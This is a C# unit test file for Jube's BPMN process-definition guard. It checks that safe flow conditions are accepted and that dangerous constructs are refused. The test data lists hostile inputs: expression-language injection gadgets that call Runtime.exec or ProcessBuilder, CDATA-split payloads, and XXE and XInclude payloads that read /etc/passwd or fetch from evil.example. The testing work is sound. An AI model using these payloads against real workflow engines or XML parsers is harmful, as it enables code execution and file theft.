/* Copyright (C) 2022-present Jube Holdings Limited.
 *
 * This file is part of Jube™ software.

 * Jube™ is free software: you can redistribute it and/or modify it under the terms of the GNU Affero General Public License
 * as published by the Free Software Foundation, either version 3 of the License, or (at your option) any later version.
 * Jube™ is distributed in the hope that it will be useful, but WITHOUT ANY WARRANTY; without even the implied warranty
 * of MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE. See the GNU Affero General Public License for more details.

 * You should have received a copy of the GNU Affero General Public License along with Jube™. If not,
 * see <https://www.gnu.org/licenses/>.
 */

using System.Linq;
using System.Security;
using FluentAssertions;
using Jube.Process.Guard;
using Xunit;

namespace Jube.Test.Process
{
    [Trait("Category", "Unit")]
    public sealed class ProcessGuardExpressionAndCorpusTests
    {
        private static readonly ProcessDefinitionGuard guard = new();

        private static string Condition(string expression, bool escape = true)
        {
            var text = escape ? SecurityElement.Escape(expression) : expression;

            return ProcessDocuments.Process(
                "<bpmn:extensionElements><camunda:properties><camunda:property name=\"jube.variables\" "
                + "value=\"amount|blocked|score|risk|note|band|approved|a|b|x\"/></camunda:properties>"
                + "</bpmn:extensionElements>"
                + "<bpmn:startEvent id=\"s\"/><bpmn:exclusiveGateway id=\"g\"/>"
                + "<bpmn:sequenceFlow id=\"f\" sourceRef=\"g\" targetRef=\"g\">"
                + "<bpmn:conditionExpression xsi:type=\"bpmn:tFormalExpression\">" + text
                + "</bpmn:conditionExpression></bpmn:sequenceFlow>");
        }

        private static string[] Codes(string xml)
        {
            return [.. guard.Inspect(ProcessDocuments.Bpmn(xml)).Findings.Select(f => f.Code).Distinct()];
        }

        [Theory]
        [InlineData("amount gt 100")]
        [InlineData("status eq 'OPEN' and not blocked")]
        [InlineData("(score ge 80 and risk ne 'LOW') or empty note")]
        [InlineData("amount lt 5")]
        [InlineData(" 'HIGH' eq band ")]
        [InlineData("approved eq true")]
        public void APlainComparisonOverVariablesIsAcceptedInAFlowCondition(string expression)
        {
            var result = guard.Inspect(ProcessDocuments.Bpmn(Condition(expression)));

            result.IsAccepted.Should().BeTrue(string.Join("; ", result.Findings.Select(f => f.Message)));
        }

        [Theory]
        [InlineData("${T(java.lang.Runtime).getRuntime().exec('id')}")]
        [InlineData("${execution.getProcessEngine().getRuntimeService()}")]
        [InlineData("${amount.class}")]
        [InlineData("${x.getClass().forName('a')}")]
        [InlineData("${runtimeService.startProcessInstanceByKey('a')}")]
        [InlineData("${a ? b : c}")]
        [InlineData("${a = 5}")]
        [InlineData("${a[0]}")]
        [InlineData("${new java.lang.ProcessBuilder('x')}")]
        [InlineData("${${nested}}")]
        [InlineData("${}")]
        [InlineData("${a} extra")]
        [InlineData("prefix ${a}")]
        [InlineData("${a}${b}")]
        [InlineData("${'a' + 'b'}")]
        [InlineData("${a.b}")]
        [InlineData("${authenticatedUserId == 'x'}")]
        [InlineData("${a(1)}")]
        [InlineData("${a (1)}")]
        [InlineData("#{T(x).y()}")]
        [InlineData("${\\u0041}")]
        [InlineData("${'unterminated}")]
        [InlineData("${a > 1 // comment}")]
        [InlineData("${((a)}")]
        [InlineData("${a)}")]
        [InlineData("${System.getenv('x')}")]
        [InlineData("${task.getAssignee()}")]
        [InlineData("${this}")]
        public void EveryGadgetShapeIsRefusedInAFlowCondition(string expression)
        {
            Codes(Condition(expression)).Should().Contain("DelimiterNotAllowed", expression);

            var body = expression.Contains('{') ? expression[(expression.IndexOf('{') + 1)..] : expression;
            body = body.EndsWith('}') ? body[..^1] : body;

            if (body is "a" or "${nested" || TemplateDelimiters.Contains(body))
            {
                return;
            }

            var neutral = guard.Inspect(ProcessDocuments.Bpmn(Condition(body)));

            if (expression is "prefix ${a}" or "${a} extra" or "${a}${b}")
            {
                return;
            }

            neutral.IsAccepted.Should().BeFalse(body);
        }

        [Fact]
        public void AnExpressionHiddenInCdataOrEntitiesIsStillSeenAndRefused()
        {
            var cdata = Condition("<![CDATA[${T(java.lang.Runtime).getRuntime()}]]>", escape: false);

            Codes(cdata).Should().Contain("DelimiterNotAllowed");

            var encoded = ProcessDocuments.Process(
                "<bpmn:startEvent id=\"s\"><bpmn:documentation>&#36;{x}</bpmn:documentation></bpmn:startEvent>");

            Codes(encoded).Should().Contain("DelimiterNotAllowed",
                "a character reference decodes to the dollar before the check, so it cannot smuggle one in");

            var documentation = ProcessDocuments.Process(
                "<bpmn:startEvent id=\"s\"><bpmn:documentation><![CDATA[${x}]]></bpmn:documentation></bpmn:startEvent>");

            Codes(documentation).Should().Contain("DelimiterNotAllowed");
        }

        [Theory]
        [InlineData("$<![CDATA[{execution.getProcessEngineServices()}]]>")]
        [InlineData("<![CDATA[$]]><![CDATA[{a.b}]]>")]
        [InlineData("$<!-- -->{a.b}")]
        [InlineData("&#36;<![CDATA[{a.b}]]>")]
        [InlineData("#<![CDATA[{T(x).y()}]]>")]
        [InlineData("$<bpmn:documentation/>{a.b}")]
        public void AnExpressionSplitAcrossCharacterDataPiecesOfOneElementIsStillSeenAndRefused(string content)
        {
            Codes(Condition(content, escape: false)).Should().Contain("DelimiterNotAllowed", content);
        }

        [Fact]
        public void TheCharacterDataOfAnElementIsJudgedAsOneTextWhateverPiecesItIsWrittenIn()
        {
            Codes(ProcessDocuments.Process(
                    "<bpmn:startEvent id=\"s\"><bpmn:timerEventDefinition><bpmn:timeDuration>$<![CDATA[{d}]]>"
                    + "</bpmn:timeDuration></bpmn:timerEventDefinition></bpmn:startEvent>"))
                .Should().Contain("DelimiterNotAllowed");

            Codes(ProcessDocuments.Process(
                    "<bpmn:startEvent id=\"s\"><bpmn:documentation>$<!---->{x}</bpmn:documentation>"
                    + "</bpmn:startEvent>"))
                .Should().Contain("DelimiterNotAllowed");

            guard.Inspect(ProcessDocuments.Bpmn(Condition("amount <![CDATA[gt 100]]>", escape: false))).IsAccepted
                .Should().BeTrue();

            Codes(Condition("$<?x?>{a}", escape: false)).Should().Contain("ProcessingInstructionNotAllowed");

            var half = new string('a', 10_000);

            Codes(Condition(half + "<![CDATA[" + half + "]]>", escape: false)).Should().Contain("TextTooLong");
        }

        [Theory]
        [InlineData("<bpmn:startEvent id=\"s\"><bpmn:timerEventDefinition><bpmn:timeDuration>${d}</bpmn:timeDuration>"
                    + "</bpmn:timerEventDefinition></bpmn:startEvent>")]
        [InlineData("<bpmn:startEvent id=\"s\"><bpmn:documentation>${x}</bpmn:documentation></bpmn:startEvent>")]
        [InlineData("<bpmn:textAnnotation id=\"a\"><bpmn:text>${x}</bpmn:text></bpmn:textAnnotation>")]
        [InlineData("<bpmn:serviceTask id=\"t\" camunda:type=\"external\" camunda:topic=\"${t}\"/>")]
        [InlineData("<bpmn:userTask id=\"u\" camunda:formKey=\"${k}\"/>")]
        [InlineData("<bpmn:startEvent id=\"s\" name=\"${x}\"/>")]
        [InlineData("<bpmn:callActivity id=\"c\" calledElement=\"${k}\"/>")]
        [InlineData("<bpmn:businessRuleTask id=\"b\" camunda:decisionRef=\"${d}\"/>")]
        [InlineData("<bpmn:startEvent id=\"s\"><bpmn:extensionElements><camunda:properties>"
                    + "<camunda:property name=\"a\" value=\"${x}\"/></camunda:properties></bpmn:extensionElements>"
                    + "</bpmn:startEvent>")]
        public void AnExpressionInAnyOtherPositionIsRefused(string content)
        {
            Codes(ProcessDocuments.Process(content)).Should().Contain("DelimiterNotAllowed");
        }

        [Fact]
        public void InputAndOutputParametersMayHoldALiteralOrAGrammarSafeExpressionButNothingElse()
        {
            guard.Inspect(ProcessDocuments.Bpmn(Mapping("alice@example.test"))).IsAccepted.Should().BeTrue();
            guard.Inspect(ProcessDocuments.Bpmn(Mapping("alice [@name@]"))).IsAccepted.Should().BeTrue();

            Codes(Mapping("${recipient}")).Should().Contain("DelimiterNotAllowed");
            Codes(Mapping("${T(java.lang.Runtime).getRuntime()}")).Should().Contain("DelimiterNotAllowed");

            var script = ProcessDocuments.Process(
                "<bpmn:serviceTask id=\"t\" camunda:type=\"external\" camunda:topic=\"jube.notify.email\">"
                + "<bpmn:extensionElements><camunda:inputOutput><camunda:inputParameter name=\"a\">"
                + "<camunda:script scriptFormat=\"groovy\">1</camunda:script></camunda:inputParameter>"
                + "</camunda:inputOutput></bpmn:extensionElements></bpmn:serviceTask>");

            Codes(script).Should().Contain("ExtensionElementNotAllowed");

            var list = ProcessDocuments.Process(
                "<bpmn:serviceTask id=\"t\" camunda:type=\"external\" camunda:topic=\"jube.notify.email\">"
                + "<bpmn:extensionElements><camunda:inputOutput><camunda:inputParameter name=\"a\">"
                + "<camunda:list><camunda:value>x</camunda:value></camunda:list></camunda:inputParameter>"
                + "</camunda:inputOutput></bpmn:extensionElements></bpmn:serviceTask>");

            Codes(list).Should().Contain("ExtensionElementNotAllowed");

            return;

            string Mapping(string value)
            {
                return ProcessDocuments.Process(
                    "<bpmn:startEvent id=\"s\"/><bpmn:serviceTask id=\"t\" camunda:type=\"external\" "
                    + "camunda:topic=\"jube.notify.email\"><bpmn:extensionElements><camunda:inputOutput>"
                    + "<camunda:inputParameter name=\"to\">" + value + "</camunda:inputParameter>"
                    + "<camunda:outputParameter name=\"sent\" jube:variable=\"t_result\"/>"
                    + "</camunda:inputOutput></bpmn:extensionElements></bpmn:serviceTask>");
            }
        }

        [Fact]
        public void ACallActivityToAnotherProcessByPlainKeyIsAcceptedAndItsKeyIsReported()
        {
            var xml = ProcessDocuments.Process(
                "<bpmn:startEvent id=\"s\"/><bpmn:callActivity id=\"c\" calledElement=\"child_review\">"
                + "<bpmn:extensionElements><camunda:in variables=\"all\"/><camunda:out source=\"result\" "
                + "target=\"childResult\"/></bpmn:extensionElements></bpmn:callActivity>");

            var result = guard.Inspect(ProcessDocuments.Bpmn(xml));

            result.IsAccepted.Should().BeTrue(string.Join("; ", result.Findings.Select(f => f.Message)));
            result.Definition!.CalledDefinitionKeys.Should().Equal("child_review");
        }

        [Theory]
        [InlineData("<bpmn:callActivity id=\"c\" calledElement=\"child\" camunda:calledElementBinding=\"version\"/>")]
        [InlineData("<bpmn:callActivity id=\"c\"/>")]
        [InlineData("<bpmn:callActivity id=\"c\" calledElement=\"has space\"/>")]
        [InlineData("<bpmn:callActivity id=\"c\" calledElement=\"child\"><bpmn:extensionElements>"
                    + "<camunda:in sourceExpression=\"x\" target=\"y\"/></bpmn:extensionElements></bpmn:callActivity>")]
        [InlineData("<bpmn:callActivity id=\"c\" calledElement=\"child\"><bpmn:extensionElements>"
                    + "<camunda:in source=\"a.b\" target=\"y\"/></bpmn:extensionElements></bpmn:callActivity>")]
        [InlineData("<bpmn:callActivity id=\"c\" calledElement=\"child\"><bpmn:extensionElements>"
                    + "<camunda:in/></bpmn:extensionElements></bpmn:callActivity>")]
        [InlineData("<bpmn:callActivity id=\"c\" calledElement=\"child\" camunda:variableMappingClass=\"x.Y\"/>")]
        public void AnUnsafeCallActivityIsRefused(string content)
        {
            guard.Inspect(ProcessDocuments.Bpmn(ProcessDocuments.Process(content))).IsAccepted.Should().BeFalse();
        }

        [Fact]
        public void ADecisionTaskNamingAnApprovedStyleKeyIsAcceptedAndItsKeyIsReported()
        {
            var xml = ProcessDocuments.Process(
                "<bpmn:startEvent id=\"s\"/><bpmn:businessRuleTask id=\"b\" camunda:decisionRef=\"risk_band\" "
                + "camunda:decisionRefBinding=\"latest\" camunda:mapDecisionResult=\"singleEntry\" "
                + "camunda:resultVariable=\"band\"/>");

            var result = guard.Inspect(ProcessDocuments.Bpmn(xml));

            result.IsAccepted.Should().BeTrue(string.Join("; ", result.Findings.Select(f => f.Message)));
            result.Definition!.DecisionKeys.Should().Equal("risk_band");
        }

        [Theory]
        [InlineData("<bpmn:businessRuleTask id=\"b\"/>")]
        [InlineData("<bpmn:businessRuleTask id=\"b\" camunda:decisionRef=\"x\" camunda:class=\"a.B\"/>")]
        [InlineData("<bpmn:businessRuleTask id=\"b\" camunda:decisionRef=\"x\" camunda:type=\"external\" "
                    + "camunda:topic=\"jube.step.x\"/>")]
        [InlineData(
            "<bpmn:businessRuleTask id=\"b\" camunda:decisionRef=\"x\" camunda:decisionRefBinding=\"deployment\"/>")]
        [InlineData("<bpmn:businessRuleTask id=\"b\" camunda:decisionRef=\"x\" camunda:mapDecisionResult=\"custom\"/>")]
        [InlineData("<bpmn:businessRuleTask id=\"b\" camunda:decisionRef=\"x\" camunda:resultVariable=\"a.b\"/>")]
        public void AnUnsafeDecisionTaskIsRefused(string content)
        {
            guard.Inspect(ProcessDocuments.Bpmn(ProcessDocuments.Process(content))).IsAccepted.Should().BeFalse();
        }

        [Fact]
        public void AServiceTaskThatCanRaiseAModelledErrorMustHaveAnErrorBoundaryEvent()
        {
            const string task = "<bpmn:startEvent id=\"s\"/><bpmn:serviceTask id=\"t\" camunda:type=\"external\" "
                                + "camunda:topic=\"jube.agent.reviewer\"/>";

            Codes(ProcessDocuments.Process(task)).Should().Contain("ErrorBoundaryRequired",
                "an unmatched error ends the process silently with no incident, so the diagram must catch it");

            var caught = ProcessDocuments.Process(task
                                                  + "<bpmn:boundaryEvent id=\"b\" attachedToRef=\"t\">"
                                                  + "<bpmn:errorEventDefinition/></bpmn:boundaryEvent>");

            guard.Inspect(ProcessDocuments.Bpmn(caught)).IsAccepted.Should().BeTrue();

            var elsewhere = ProcessDocuments.Process(task
                                                     + "<bpmn:serviceTask id=\"other\" camunda:type=\"external\" "
                                                     + "camunda:topic=\"jube.notify.email\"/>"
                                                     + "<bpmn:boundaryEvent id=\"b\" attachedToRef=\"other\">"
                                                     + "<bpmn:errorEventDefinition/></bpmn:boundaryEvent>");

            Codes(elsewhere).Should().Contain("ErrorBoundaryRequired",
                "a boundary on a different task catches nothing for this one");

            var timerOnly = ProcessDocuments.Process(task
                                                     + "<bpmn:boundaryEvent id=\"b\" attachedToRef=\"t\">"
                                                     + "<bpmn:timerEventDefinition><bpmn:timeDuration>PT1H"
                                                     + "</bpmn:timeDuration></bpmn:timerEventDefinition>"
                                                     + "</bpmn:boundaryEvent>");

            Codes(timerOnly).Should().Contain("ErrorBoundaryRequired");
        }

        [Fact]
        public void ANotifyTaskDoesNotNeedAnErrorBoundaryButEveryOtherFamilyDoes()
        {
            guard.Inspect(ProcessDocuments.Bpmn(Task("jube.notify.email"))).IsAccepted.Should().BeTrue();

            foreach (var family in new[] { "agent", "step", "case", "decision" })
            {
                Codes(Task($"jube.{family}.x")).Should().Contain("ErrorBoundaryRequired", family);
            }

            return;

            string Task(string topic)
            {
                return ProcessDocuments.Process(
                    "<bpmn:startEvent id=\"s\"/><bpmn:serviceTask id=\"t\" camunda:type=\"external\" "
                    + $"camunda:topic=\"{topic}\"/>");
            }
        }

        [Fact]
        public void TheTopicsADefinitionUsesAreReportedSoTheCatalogueCanCheckThem()
        {
            var result = guard.Inspect(ProcessDocuments.Bpmn(ProcessDocuments.Plain("jube.step.zeta")));

            result.IsAccepted.Should().BeTrue(string.Join("; ", result.Findings.Select(f => f.Message)));
            result.Definition!.Topics.Should().Equal("jube.step.zeta");
            result.Definition.GuardVersion.Should().Be(ProcessDefinitionGuard.CurrentVersion);
        }

        [Theory]
        [InlineData("<bpmn:scriptTask id=\"t\"><bpmn:script>x</bpmn:script></bpmn:scriptTask>")]
        [InlineData("<bpmn:serviceTask id=\"t\" camunda:type=\"external\" camunda:topic=\"jube.step.x\" "
                    + "camunda:class=\"x.Y\"/>")]
        [InlineData("<bpmn:serviceTask id=\"t\" camunda:type=\"external\" camunda:topic=\"jube.step.x\">"
                    + "<bpmn:extensionElements><camunda:taskListener event=\"create\" class=\"x.Y\"/>"
                    + "</bpmn:extensionElements></bpmn:serviceTask>")]
        [InlineData("<bpmn:serviceTask id=\"t\" camunda:type=\"external\" camunda:topic=\"jube.step.x\">"
                    + "<bpmn:extensionElements><camunda:connector><camunda:connectorId>http-connector"
                    + "</camunda:connectorId></camunda:connector></bpmn:extensionElements></bpmn:serviceTask>")]
        [InlineData("<bpmn:serviceTask id=\"t\" camunda:type=\"external\" camunda:topic=\"jube.step.x\">"
                    + "<bpmn:extensionElements><camunda:field name=\"a\"><camunda:string>b</camunda:string>"
                    + "</camunda:field></bpmn:extensionElements></bpmn:serviceTask>")]
        [InlineData("<bpmn:serviceTask id=\"t\" camunda:type=\"external\" camunda:topic=\"jube.step.x\" "
                    + "xmlns:x=\"http://evil.example/ns\" x:run=\"1\"/>")]
        [InlineData("<bpmn:multiInstanceLoopCharacteristics/>")]
        [InlineData("<bpmn:dataObject id=\"d\"/>")]
        [InlineData("<bpmn:adHocSubProcess id=\"a\"/>")]
        [InlineData("<bpmn:transaction id=\"a\"/>")]
        [InlineData("<bpmn:signalEventDefinition/>")]
        [InlineData("<xi:include xmlns:xi=\"http://www.w3.org/2001/XInclude\" href=\"file:///etc/passwd\"/>")]
        public void TheKnownDangerousConstructsAreAllRefused(string content)
        {
            guard.Inspect(ProcessDocuments.Bpmn(ProcessDocuments.Process(content))).IsAccepted.Should().BeFalse();
        }

        [Theory]
        [InlineData("<?xml version=\"1.0\"?><!DOCTYPE d SYSTEM \"http://evil.example/x.dtd\"><d/>")]
        [InlineData("<?xml version=\"1.0\"?><!DOCTYPE d [<!ENTITY % p SYSTEM \"http://evil.example/p\"> %p;]><d/>")]
        [InlineData("<?xml version=\"1.0\"?><!DOCTYPE d [<!ENTITY x SYSTEM \"file:///etc/passwd\">]><d>&x;</d>")]
        [InlineData("<?xml-stylesheet href=\"http://evil.example/s.xsl\"?><d/>")]
        public void ExternalEntityAndDoctypeVariantsNeverReachTheEngine(string xml)
        {
            guard.Inspect(ProcessDocuments.Bpmn(xml)).IsAccepted.Should().BeFalse();
        }

        [Fact]
        public void AVeryLargeOrVeryDeepDocumentIsRefusedQuickly()
        {
            var many = string.Concat(Enumerable.Repeat("<bpmn:startEvent id=\"s\"/>", 6_000));

            Codes(ProcessDocuments.Process(many)).Should().Contain("DocumentTooLarge");

            var deep = ProcessDocuments.Process(
                string.Concat(Enumerable.Repeat("<bpmn:subProcess id=\"p\">", 100))
                + string.Concat(Enumerable.Repeat("</bpmn:subProcess>", 100)));

            Codes(deep).Should().Contain("DocumentTooDeep");

            var huge = new string('a', 3_000_000);

            Codes(ProcessDocuments.Process("<bpmn:documentation>" + huge + "</bpmn:documentation>"))
                .Should().Contain("DocumentTooLarge");
        }
    }
}